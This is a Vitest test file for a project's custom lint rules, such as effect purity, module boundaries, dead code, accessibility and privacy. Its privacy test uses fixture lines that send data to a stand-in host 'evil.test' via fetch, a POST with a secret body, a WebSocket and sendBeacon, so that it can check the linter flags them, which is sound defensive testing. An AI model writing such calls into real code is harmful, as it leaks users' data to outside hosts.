import { parseSync } from "oxc-parser";
import { describe, expect, it } from "vitest";
import { checkNoTypeCasts } from "./algebra/casts.mjs";
import { checkImmutability } from "./algebra/immutability.mjs";
import { checkNoNullable } from "./algebra/nullable.mjs";
import { checkSumStateModeling } from "./algebra/sumstate.mjs";
import { checkNoSwitch } from "./algebra/switch.mjs";
import { checkNoThrow } from "./algebra/throw.mjs";
import { checkRightAssocFlatMap } from "./effect/assoc.mjs";
import { checkHandlerBoundary } from "./effect/boundary.mjs";
import { checkTypedChannels } from "./effect/channels.mjs";
import { checkNoDiscardedEffects } from "./effect/discard.mjs";
import { checkFreerEncapsulation } from "./effect/encapsulation.mjs";
import { checkInterpreterBoundary } from "./effect/interpreter.mjs";
import { checkNoDirectIo } from "./effect/io.mjs";
import { checkPrivacyNoninterference } from "./security/privacy.mjs";
import { checkEffectPurity } from "./effect/purity.mjs";
import { checkEffectSignatures } from "./effect/signature.mjs";
import { checkUnusedEffects } from "./effect/unused.mjs";
import { checkWiringBoundary } from "./effect/wiring.mjs";
import { checkModuleCohesion } from "./fsd/cohesion.mjs";
import { checkReachableModules } from "./fsd/deadcode.mjs";
import { checkDirectoryDirection } from "./fsd/direction.mjs";
import { checkNoHomonymTypes } from "./fsd/homonym.mjs";
import { checkNoReactHooks } from "./react/hooks.mjs";
import { checkAriaAttributes } from "./style/aria.mjs";
import { checkUiPrimitives } from "./style/primitives.mjs";
import { checkStyleTokens } from "./style/tokens.mjs";
import { checkMealyTestObligation } from "./test/mealytest.mjs";
import { checkWireTestObligation } from "./test/wiretest.mjs";

function parseFixture(rel, code) {
  const { program } = parseSync(rel, code, { sourceType: "module" });
  return { rel, program };
}

describe("Free Monad & Effect lint rules (fixture tests)", () => {
  it("encapsulation: catches raw Freer tags and .cont access, allows combinators", () => {
    const badTag = parseFixture("src/entities/x/model/a.ts", 'const e = { tag: "impure", op: 1 };');
    const badCont = parseFixture("src/entities/x/model/b.ts", "const next = step.cont(1);");
    const good = parseFixture("src/entities/x/model/c.ts", 'const e = perform({ kind: "Ping" });');

    expect(checkFreerEncapsulation([badTag]).length).toBeGreaterThan(0);
    expect(checkFreerEncapsulation([badCont]).length).toBeGreaterThan(0);
    expect(checkFreerEncapsulation([good])).toEqual([]);
  });

  it("purity: catches async, timers, Date.now, Math.random, and DOM globals in pure layers", () => {
    const badAsync = parseFixture("src/entities/x/model/a.ts", "async function f() { return 1; }");
    const badClock = parseFixture("src/entities/x/model/b.ts", "const t = Date.now();");
    const badRand = parseFixture("src/entities/x/model/c.ts", "const r = Math.random();");
    const badDom = parseFixture("src/entities/x/model/d.ts", "const h = window.innerHeight;");
    const good = parseFixture(
      "src/entities/x/model/e.ts",
      "export const add = (a: number, b: number) => a + b;",
    );

    expect(checkEffectPurity([badAsync]).length).toBeGreaterThan(0);
    expect(checkEffectPurity([badClock]).length).toBeGreaterThan(0);
    expect(checkEffectPurity([badRand]).length).toBeGreaterThan(0);
    expect(checkEffectPurity([badDom]).length).toBeGreaterThan(0);
    expect(checkEffectPurity([good])).toEqual([]);
  });

  it("wiring: catches Freer tree construction and raw wiring in api/entrypoints, allows in model/", () => {
    const badApi = parseFixture("src/entities/x/api/h.ts", 'const p = perform({ kind: "Ping" });');
    const badSubst = parseFixture("src/entities/x/api/w.ts", "const p = subst(w, m);");
    const badCompose = parseFixture("src/app/entrypoints/x/i.ts", "const w = composeWire(a, b);");
    const goodModel = parseFixture(
      "src/entities/x/model/p.ts",
      'const p = subst(w, perform({ kind: "Ping" }));',
    );

    expect(checkWiringBoundary([badApi]).length).toBeGreaterThan(0);
    expect(checkWiringBoundary([badSubst]).length).toBeGreaterThan(0);
    expect(checkWiringBoundary([badCompose]).length).toBeGreaterThan(0);
    expect(checkWiringBoundary([goodModel])).toEqual([]);
  });

  it("unused: auto-discovers *Op and *Cmd types and catches unemitted kinds", () => {
    const def = parseFixture(
      "src/entities/x/model/ops.ts",
      'export type SampleOp = { readonly kind: "Used" } | { readonly kind: "Dead" };',
    );
    const user = parseFixture(
      "src/entities/x/model/use.ts",
      'const x = { kind: "Used" as const };',
    );

    const errs = checkUnusedEffects([def, user]);
    expect(errs).toHaveLength(1);
    expect(errs[0]).toContain("Dead");
  });

  it("io, interpreter & boundary: catches direct I/O, unauthorized interpret, and api imports", () => {
    const badIo = parseFixture(
      "src/entities/x/model/a.ts",
      'const r = fetch("https://example.com");',
    );
    const badInterp = parseFixture("src/entities/x/model/b.ts", "interpretAsync(p, h);");
    const badProgram = parseFixture("src/entities/x/model/p.ts", "startProgram(cfg);");
    const goodProgram = parseFixture(
      "src/app/entrypoints/background/index.ts",
      "startProgram(cfg);",
    );
    const badBoundary = parseFixture("src/entities/x/model/c.ts", 'import { x } from "../api/x";');

    expect(checkNoDirectIo([badIo]).length).toBeGreaterThan(0);
    expect(checkInterpreterBoundary([badInterp]).length).toBeGreaterThan(0);
    expect(checkInterpreterBoundary([badProgram]).length).toBe(1);
    expect(checkInterpreterBoundary([goodProgram])).toEqual([]);
    expect(checkHandlerBoundary([badBoundary]).length).toBeGreaterThan(0);
  });

  it("discard: catches standalone discarded Freer calls, allows returned/bound calls", () => {
    const bad = parseFixture("src/entities/x/model/a.ts", 'ocrPerform({ kind: "CheckAbort" });');
    const good = parseFixture(
      "src/entities/x/model/b.ts",
      'export const p = () => ocrPerform({ kind: "CheckAbort" });',
    );
    expect(checkNoDiscardedEffects([bad]).length).toBe(1);
    expect(checkNoDiscardedEffects([good])).toEqual([]);
  });

  it("homonym: catches exported types sharing the same name across modules", () => {
    const f1 = parseFixture("src/a.ts", "export interface Item { readonly id: string }");
    const f2 = parseFixture("src/b.ts", "export type Item = { readonly name: string };");
    expect(checkNoHomonymTypes([f1, f2]).length).toBe(1);
  });

  it("signature: transitive fail-closed allowlist rejects Promise, DOM, WebSocket, and nested capability escapes", () => {
    const badPromise = parseFixture(
      "src/entities/x/model/ops.ts",
      "export interface BadAnswers { readonly Foo: Promise<string> }",
    );
    const badWebSocket = parseFixture(
      "src/entities/x/model/ops2.ts",
      'export type BadOp = { readonly kind: "Send"; readonly sock: WebSocket };',
    );
    const nestedBadTypes = parseFixture(
      "src/entities/x/model/types.ts",
      "export interface NestedBox { readonly canvas: HTMLCanvasElement; readonly onDone: () => void }",
    );
    const nestedOp = parseFixture(
      "src/entities/x/model/ops3.ts",
      'import type { NestedBox } from "./types"; export type NestedOp = { readonly kind: "Use"; readonly box: NestedBox };',
    );
    const goodTypes = parseFixture(
      "src/entities/x/model/ok-types.ts",
      "export interface OkBox { readonly x: number; readonly label: string }",
    );
    const good = parseFixture(
      "src/entities/x/model/ok.ts",
      'import type { OkBox } from "./ok-types"; export type GoodOp = { readonly kind: "Echo"; readonly box: OkBox; readonly items: readonly string[] };',
    );
    expect(checkEffectSignatures([badPromise]).length).toBe(1);
    expect(checkEffectSignatures([badWebSocket]).length).toBe(1);
    expect(checkEffectSignatures([nestedBadTypes, nestedOp]).length).toBe(2);
    expect(checkEffectSignatures([goodTypes, good])).toEqual([]);
  });

  it("assoc: forbids left-associated flatMap(flatMap(...), ...) nesting", () => {
    const bad = parseFixture("src/entities/x/model/a.ts", "const r = flatMap(flatMap(m, f), g);");
    const good = parseFixture(
      "src/entities/x/model/b.ts",
      "const r = flatMap(m, (x) => flatMap(f(x), g));",
    );
    expect(checkRightAssocFlatMap([bad]).length).toBe(1);
    expect(checkRightAssocFlatMap([good])).toEqual([]);
  });

  it("cohesion: detects LCOM4 > 1 disconnected function groups, passes cohesive modules", () => {
    const low = parseFixture(
      "src/shared/lib/bag.ts",
      "export function alpha(x: number) { return x + 1; } export function beta(s: string) { return s.trim(); }",
    );
    const high = parseFixture(
      "src/shared/lib/ok.ts",
      "function step(x: number) { return x + 1; } export function run(x: number) { return step(x) * 2; }",
    );
    expect(checkModuleCohesion([low]).length).toBe(1);
    expect(checkModuleCohesion([high])).toEqual([]);
  });

  it("direction: detects circular module and directory runtime dependencies", () => {
    const a = parseFixture("src/a/x.ts", 'import { y } from "../b/y"; export const x = y;');
    const b = parseFixture("src/b/y.ts", 'import { x } from "../a/x"; export const y = x;');
    expect(checkDirectoryDirection([a, b]).length).toBeGreaterThan(0);
  });

  it("deadcode: detects unreachable modules (even through barrels) and unused exported values", () => {
    const entry = parseFixture(
      "src/app/entrypoints/main.ts",
      'import { used } from "../../shared/lib"; export const main = used;',
    );
    const barrel = parseFixture(
      "src/shared/lib/index.ts",
      'export { used } from "./used"; export { dead } from "./orphan";',
    );
    const usedMod = parseFixture(
      "src/shared/lib/used.ts",
      "export const used = 1; export const unusedConst = 2;",
    );
    const orphan = parseFixture("src/shared/lib/orphan.ts", "export const dead = 3;");
    const errs = checkReachableModules([entry, barrel, usedMod, orphan]);
    expect(errs.some((e) => e.includes("orphan.ts"))).toBe(true);
    expect(errs.some((e) => e.includes('unused exported value "unusedConst"'))).toBe(true);
  });

  it("wiretest: requires co-located test file for modules defining Wire", () => {
    const untestedWire = parseFixture(
      "src/entities/x/model/untested.ts",
      "export const w = createWire({});",
    );
    expect(checkWireTestObligation([untestedWire]).length).toBe(1);
  });

  it("mealytest: requires co-located .pbt.ts for modules defining Mealy update transitions", () => {
    const untestedMealy = parseFixture(
      "src/app/model/untested/update.ts",
      "export function updateFoo(m: S, msg: M): Transition<S, C> { return [m, []]; }",
    );
    expect(checkMealyTestObligation([untestedMealy]).length).toBe(1);
  });

  it("channels: requires explicit type argument on chrome.*.sendMessage calls", () => {
    const untyped = parseFixture(
      "src/app/entrypoints/x.ts",
      'chrome.runtime.sendMessage({ type: "ocr:warm" });',
    );
    const typed = parseFixture(
      "src/app/entrypoints/y.ts",
      'chrome.runtime.sendMessage<ContentToBgMsg, Res>({ type: "ocr:warm" });',
    );
    expect(checkTypedChannels([untyped]).length).toBe(1);
    expect(checkTypedChannels([typed])).toEqual([]);
  });

  it("privacy: enforces noninterference (GET-only omit fetch in opfs, bans body/POST/WebSocket/sendBeacon)", () => {
    const unauthorizedFetch = parseFixture("src/app/api/leak.ts", 'fetch("https://evil.test");');
    const postInOpfs = parseFixture(
      "src/features/ocr/api/cache/opfs.ts",
      'fetch(url, { method: "POST", body: "secret", credentials: "omit" });',
    );
    const ws = parseFixture("src/app/api/ws.ts", 'new WebSocket("wss://evil.test");');
    const beacon = parseFixture("src/app/api/b.ts", 'navigator.sendBeacon("https://evil.test");');
    const safeOpfs = parseFixture(
      "src/features/ocr/api/cache/opfs.ts",
      'fetch(url, { mode: "cors", credentials: "omit" });',
    );
    expect(checkPrivacyNoninterference([unauthorizedFetch]).length).toBe(2);
    expect(checkPrivacyNoninterference([postInOpfs]).length).toBe(3);
    expect(checkPrivacyNoninterference([ws]).length).toBe(1);
    expect(checkPrivacyNoninterference([beacon]).length).toBe(1);
    expect(checkPrivacyNoninterference([safeOpfs])).toEqual([]);
  });

  it("stale exception detection: reports when an exempted file has zero violations", () => {
    const cleanExempt = parseFixture("src/shared/model/brand.ts", "export const x = 1;");
    const errs = checkNoTypeCasts([cleanExempt]);
    expect(errs.some((e) => e.includes("stale exception"))).toBe(true);
  });
});

describe("Algebra & Style lint rules (fixture tests)", () => {
  it("catches casts, mutations, throws, nullables, switches, hooks, and raw style tokens", () => {
    expect(checkNoTypeCasts([parseFixture("src/a.ts", "const x = 1 as unknown;")]).length).toBe(1);
    expect(checkImmutability([parseFixture("src/a.ts", "let x = 1;")]).length).toBe(1);
    expect(checkNoThrow([parseFixture("src/a.ts", 'throw new Error("x");')]).length).toBe(1);
    expect(checkNoNullable([parseFixture("src/a.ts", "type T = string | null;")]).length).toBe(1);
    expect(checkNoSwitch([parseFixture("src/a.ts", "switch (x) { default: break; }")]).length).toBe(
      1,
    );
    expect(checkNoReactHooks([parseFixture("src/a.tsx", "useState(0);")]).length).toBe(1);
    expect(
      checkStyleTokens([parseFixture("src/a.css.ts", 'export const s = { color: "#fff" };')])
        .length,
    ).toBe(1);
  });

  it("sumstate: catches parallel tag+payload products and multiple is* boolean flags", () => {
    const parallelTag = parseFixture(
      "src/app/model/bad.ts",
      'type Mode = "closed" | "overlay"; interface State { readonly mode: Mode; readonly overlay: { readonly open: boolean }; }',
    );
    const boolExplosion = parseFixture(
      "src/app/model/flags.ts",
      "interface FetchState { readonly isLoading: boolean; readonly isError: boolean; }",
    );
    const sumOk = parseFixture(
      "src/app/model/good.ts",
      'type State = { readonly kind: "closed" } | { readonly kind: "overlay"; readonly open: boolean };',
    );
    expect(checkSumStateModeling([parallelTag]).length).toBe(1);
    expect(checkSumStateModeling([boolExplosion]).length).toBe(1);
    expect(checkSumStateModeling([sumOk])).toEqual([]);
  });

  it("aria: requires aria-label on interactive JSX elements", () => {
    const missing = parseFixture("src/widgets/x/A.tsx", "<button onClick={f}>Go</button>");
    const okBtn = parseFixture(
      "src/widgets/x/B.tsx",
      '<button aria-label="Go" onClick={f}>Go</button>',
    );
    const stopPropOnly = parseFixture(
      "src/widgets/x/C.tsx",
      "<img onClick={(e) => e.stopPropagation()} />",
    );
    expect(checkAriaAttributes([missing]).length).toBe(1);
    expect(checkAriaAttributes([okBtn, stopPropOnly])).toEqual([]);
  });

  it("primitives: forbids raw interactive HTML tags outside shared/ui/components/", () => {
    const rawBtn = parseFixture("src/widgets/x/A.tsx", '<button aria-label="Go">Go</button>');
    const rawInput = parseFixture("src/widgets/x/B.tsx", '<input aria-label="Search" />');
    const inPrimitives = parseFixture(
      "src/shared/ui/components/Button.tsx",
      '<button aria-label="Go">Go</button>',
    );
    const ssotBtn = parseFixture("src/widgets/x/C.tsx", '<Button aria-label="Go">Go</Button>');
    expect(checkUiPrimitives([rawBtn]).length).toBe(1);
    expect(checkUiPrimitives([rawInput]).length).toBe(1);
    expect(checkUiPrimitives([inPrimitives, ssotBtn])).toEqual([]);
  });
});
